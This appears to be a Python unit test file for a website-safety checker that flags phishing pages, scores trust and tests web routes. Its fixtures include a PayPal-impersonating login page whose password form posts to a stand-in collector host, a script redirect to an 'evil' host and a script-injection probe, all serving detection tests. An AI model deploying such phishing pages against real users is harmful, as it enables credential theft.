import unittest

import content_analyzer as ca
import website_review as wr


def page(body, url, ctype="text/html"):
    return {"status": "ok", "http_status": 200, "content_type": ctype, "body": body.encode(), "final_url": url}


PHISH = """<html><head><title>PayPal - Log in</title></head><body>
<form action="https://collector.evil.xyz/p.php" method="post"><input type="password" name="pw"></form>
<p>Your account has been suspended. Verify your identity.</p></body></html>"""
CLEAN = """<html><head><title>Shop</title></head><body><a href="/privacy">Privacy</a>
<a href="/contact">Contact</a><a href="/terms">Terms</a></body></html>"""


class CrawlerTests(unittest.TestCase):
    def test_phishing_page_flags_and_caps(self):
        r = ca.analyze_site("https://paypa1-secure.top/", fetch=lambda u, *a: page(PHISH, u))
        titles = [f["title"] for f in r["findings"]]
        self.assertIn("Login form sends data to another site", titles)
        self.assertTrue(any("PayPal" in t for t in titles))
        self.assertLessEqual(r["points"], ca.MAX_CONTENT_POINTS)

    def test_clean_page_has_no_findings_and_positives(self):
        r = ca.analyze_site("https://www.myshop.com/", fetch=lambda u, *a: page(CLEAN, u))
        self.assertEqual(r["findings"], [])
        self.assertIn("privacy", r["positives"])

    def test_official_brand_login_not_flagged(self):
        r = ca.analyze_site("https://www.paypal.com/signin", fetch=lambda u, *a: page(
            "<title>PayPal</title><form action='/auth'><input type=password></form>", u))
        self.assertFalse(any(f["id"] == "brand_login" for f in r["findings"]))

    def test_unreachable_and_non_html(self):
        self.assertEqual(ca.analyze_site("https://x.example/", fetch=lambda u, *a: {"status": "blocked"})["status"], "blocked")
        r = ca.analyze_site("https://x.example/f", fetch=lambda u, *a: page("x", u, "application/pdf"))
        self.assertEqual(r["status"], "not_html")

    def test_follows_only_same_site_pages(self):
        seen = []

        def fetch(u, *a):
            seen.append(u)
            return page('<a href="/login">Login</a><a href="https://other.com/login">x</a>', u)
        ca.analyze_site("https://www.a.com/", fetch=fetch)
        self.assertTrue(all("other.com" not in u for u in seen))
        self.assertIn("https://www.a.com/login", seen)


class ReviewTests(unittest.TestCase):
    def base(self, **over):
        r = {"url": "https://x.example", "hostname": "x.example", "score": 10, "risk_level": "Low",
             "findings": [], "recommendations": [], "threat_feeds": [], "redirect_chain": None,
             "live_checks": {"dns": {"status": "resolved"}, "tls": {"status": "valid"},
                             "registration": {"status": "available", "registered_days_ago": 900},
                             "reputation": {"status": "not_configured"}}}
        r.update(over)
        return r

    def test_content_points_raise_score_and_lower_trust(self):
        r = self.base()
        crawl = ca.analyze_site("https://x.example/", fetch=lambda u, *a: page(PHISH, u))
        wr.merge_crawl(r, crawl)
        review = wr.build_review(r)
        self.assertGreaterEqual(r["score"], 61)
        self.assertEqual(review["verdict"], "Likely unsafe")
        self.assertLessEqual(review["trust_score"], 25)
        content = next(s for s in review["stages"] if s["key"] == "content")
        self.assertEqual(content["status"], "danger")

    def test_offline_gives_low_confidence_not_trustworthy(self):
        r = self.base(live_checks={"dns": {"status": "unavailable"}, "tls": {"status": "unavailable"},
                                   "registration": {"status": "unavailable"}, "reputation": {"status": "not_configured"}})
        wr.merge_crawl(r, wr.run_crawl(r, allow_external=False))
        review = wr.build_review(r)
        self.assertEqual(review["confidence"], "Low")
        self.assertNotEqual(review["verdict"], "Looks trustworthy")

    def test_clean_but_unknown_site_is_not_called_safe(self):
        r = self.base(live_checks={"dns": {"status": "resolved"}, "tls": {"status": "unavailable"},
                                   "registration": {"status": "unavailable"}, "reputation": {"status": "not_configured"}})
        wr.merge_crawl(r, ca.analyze_site("https://x.example/", fetch=lambda u, *a: {"status": "unreachable"}))
        wr.enrich(r, allow_external=False)
        review = wr.build_review(r)
        self.assertLess(review["trust_score"], 60)
        self.assertEqual(review["verdict"], "Unverified: not enough evidence")

    def test_established_site_earns_high_trust(self):
        r = self.base(hostname="shop.example", score=0,
                      threat_feeds=[{"provider": "URLhaus", "status": "not_listed"}, {"provider": "OpenPhish", "status": "not_listed"}])
        r["live_checks"]["tls"] = {"status": "valid", "version": "TLSv1.3", "subject_org": "Shop Ltd", "cert_age_days": 90}
        r["live_checks"]["registration"]["registered_days_ago"] = 1500
        wr.merge_crawl(r, ca.analyze_site("https://shop.example/", fetch=lambda u, *a: page(CLEAN, u)))
        wr.enrich(r, allow_external=False)
        review = wr.build_review(r)
        self.assertGreaterEqual(review["trust_score"], 80)
        self.assertEqual(review["verdict"], "Looks legitimate")

    def test_new_young_domain_with_no_evidence_stays_low(self):
        r = self.base(hostname="fresh.top")
        r["live_checks"]["registration"] = {"status": "available", "registered_days_ago": 5}
        wr.enrich(r, allow_external=False)
        self.assertLess(wr.build_review(r)["trust_score"], 60)

    def test_free_hosting_and_extra_page_signals(self):
        import site_signals as ss
        self.assertTrue(ss.host_findings("my-bank-login.duckdns.org"))
        self.assertFalse(ss.host_findings("www.example.com"))
        html = '<title>x</title><form><input type=password></form><script>window.location="http://evil.example/a"</script>'
        r = ca.analyze_site("https://a.example/", fetch=lambda u, *a: page(html, u))
        ids = {f["id"] for f in r["findings"]}
        self.assertIn("js_redirect", ids)
        self.assertIn("thin_form_page", ids)

    def test_feed_listing_marks_threat_stage_danger(self):
        r = self.base(threat_feeds=[{"provider": "OpenPhish", "status": "listed"}])
        review = wr.build_review(r)
        self.assertEqual(next(s for s in review["stages"] if s["key"] == "threats")["status"], "danger")

    def test_stage_routing(self):
        self.assertEqual(wr.stage_of({"title": "Looks like PayPal"}), "authenticity")
        self.assertEqual(wr.stage_of({"title": "Listed by threat intelligence feed"}), "threats")
        self.assertEqual(wr.stage_of({"title": "HTTPS certificate verification failed"}), "server")
        self.assertEqual(wr.stage_of({"title": "Known URL shortener"}), "address")


if __name__ == "__main__":
    unittest.main()


class EvaluationSmokeTest(unittest.TestCase):
    def test_harness_runs_and_beats_chance(self):
        import importlib.util, os
        path = os.path.join(os.path.dirname(os.path.dirname(__file__)), "evaluation", "evaluate.py")
        spec = importlib.util.spec_from_file_location("evaluate", path)
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        out = mod.main()
        self.assertGreaterEqual(out["accuracy"], 85)
        self.assertEqual(out["fp"], 0)


class CheckEverythingRoutes(unittest.TestCase):
    def setUp(self):
        import os, tempfile
        import app as A
        self.tmp = tempfile.TemporaryDirectory()
        A.app.config.update(TESTING=True, EXTENSIONGUARD_DB=os.path.join(self.tmp.name, "t.db"),
                            DISABLE_EXTERNAL_LOOKUPS=True, WTF_CSRF_ENABLED=False)
        import database
        database.init_db(A.app.config["EXTENSIONGUARD_DB"])
        self.client = A.app.test_client()
        self.addCleanup(self.tmp.cleanup)

    def token(self):
        import re
        html = self.client.get("/check").get_data(as_text=True)
        return re.search(r'name="csrf_token" value="([^"]+)"', html).group(1)

    def test_page_and_url_path(self):
        self.assertIn(b"Check anything", self.client.get("/check").data)
        r = self.client.post("/check", data={"value": "paypa1-login.top", "csrf_token": self.token()})
        self.assertEqual(r.status_code, 200)
        self.assertIn(b"What moved the score", r.data)
        self.assertIn(b"verdict-title", r.data)

    def test_email_needs_consent_and_empty_rejected(self):
        t = self.token()
        r = self.client.post("/check", data={"value": "a@b.com", "csrf_token": t})
        self.assertIn(r.status_code, (400,))
        r = self.client.post("/check", data={"value": "", "csrf_token": t})
        self.assertEqual(r.status_code, 400)

    def test_home_has_quick_box(self):
        self.assertIn(b"hero-check", self.client.get("/").data)


class RecheckTests(CheckEverythingRoutes):
    def test_second_check_shows_previous(self):
        t = self.token()
        self.client.post("/check", data={"value": "example.org", "csrf_token": t})
        r = self.client.post("/check", data={"value": "example.org", "csrf_token": t})
        self.assertIn(b"Last checked", r.data)

    def test_last_scan_none_for_unknown(self):
        import database
        import app as A
        self.assertIsNone(database.last_scan("website", "nope.example", path=A.app.config["EXTENSIONGUARD_DB"]))


class PrefillTests(CheckEverythingRoutes):
    def test_ext_param_prefills_only_valid_ids(self):
        good = "a" * 32
        self.assertIn(good.encode(), self.client.get(f"/tools/extension-analyzer?ext={good}").data)
        self.assertNotIn(b"<script", self.client.get("/tools/extension-analyzer?ext=<script>").data.split(b"value=")[1][:40])
